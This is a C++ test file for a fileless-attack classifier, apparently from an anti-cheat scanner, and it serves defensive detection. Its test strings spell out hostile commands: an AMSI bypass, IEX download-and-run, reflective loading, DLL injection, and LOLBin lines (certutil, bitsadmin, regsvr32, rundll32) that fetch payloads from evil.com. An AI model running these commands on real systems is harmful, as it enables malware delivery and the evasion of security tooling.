#ifdef ROOT_USE_VMP
#include "protection/Integrity.hpp"
#include "protection/ProtectedString.hpp"
#endif
#include "scanner/FilelessChecks.hpp"
#include <iostream>
#include <stdexcept>
int main(){
#ifdef ROOT_USE_VMP
    if(!protection::Initialize()||!protection::Healthy())return 10;
    struct Stop{~Stop(){protection::Shutdown();}} stop;
    if(ROOT_STRING("Root string ownership fixture").size()!=29)return 11;
#endif
    auto expect=[](bool value){if(!value)throw std::runtime_error("Fileless classifier regression");};
    expect(scanner::FilelessIndicator("New-Object Net.WebClient; Invoke-RestMethod https://example.com").empty());
    expect(scanner::FilelessIndicator("DownloadString('https://example.com')").empty());
    expect(!scanner::FilelessIndicator("IEX (New-Object Net.WebClient).DownloadString('https://example.com')").empty());
    expect(!scanner::FilelessIndicator("[Reflection.Assembly]::Load([Convert]::FromBase64String($data))").empty());
    expect(!scanner::FilelessIndicator("VirtualAlloc Marshal GetDelegateForFunctionPointer").empty());
    expect(!scanner::FilelessIndicator("[System.Reflection.Assembly]::Load([System.IO.File]::ReadAllBytes('payload.png'))").empty());
    expect(!scanner::FilelessIndicator("Set-PSBreakpoint -Command 'Microsoft.PowerShell.Core\\ScriptBlock'").empty());
    expect(!scanner::FilelessIndicator("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)").empty());
    expect(!scanner::FilelessIndicator("EtwEventWrite VirtualProtect 0xC3").empty());
    expect(!scanner::FilelessIndicator("mavinject 1234 /INJECTRUNNING C:\\cheat.dll").empty());
    expect(!scanner::FilelessIndicator("SyncAppvPublishingServer.vbs \"n; (New-Object Net.WebClient).DownloadString('http://127.0.0.1/s')|IEX\"").empty());
    expect(!scanner::FilelessIndicator("pubprn.vbs 127.0.0.1 script:http://evil.com/payload.sct").empty());
    expect(!scanner::FilelessIndicator("pcalua.exe -a C:\\temp\\loader.exe").empty());
    expect(!scanner::FilelessIndicator("certutil.exe -decode payload.png cheat.dll").empty());
    expect(!scanner::FilelessIndicator("certutil.exe -urlcache -split -f http://evil.com/stage.png C:\\temp\\stage.png").empty());
    expect(!scanner::FilelessIndicator("bitsadmin.exe /transfer myjob http://evil.com/payload.png C:\\temp\\payload.png").empty());
    expect(!scanner::FilelessIndicator("wmic process call create 'powershell.exe'").empty());
    expect(!scanner::FilelessIndicator("jcmd 1234 JVMTI.agent_load C:\\temp\\cheat.dll").empty());
    expect(!scanner::FilelessIndicator("regsvr32.exe /s /u /i:http://evil.com/payload.sct scrobj.dll").empty());
    expect(!scanner::FilelessIndicator("rundll32.exe url.dll,FileProtocolHandler http://evil.com").empty());
    expect(!scanner::FilelessIndicator("rundll32.exe C:\\temp\\image.png:stage.dll,DllMain").empty());
    expect(scanner::FilelessIndicator("certutil -hashfile mymod.jar SHA256").empty());
    expect(scanner::FilelessIndicator("bitsadmin /list /allusers").empty());
#ifdef ROOT_USE_VMP
    if(!protection::VerifyNow()||!protection::Healthy())return 12;
#endif
    std::cout<<"PASS fileless combinations, LOLBins, ADS, and benign single-token cases\n";
}
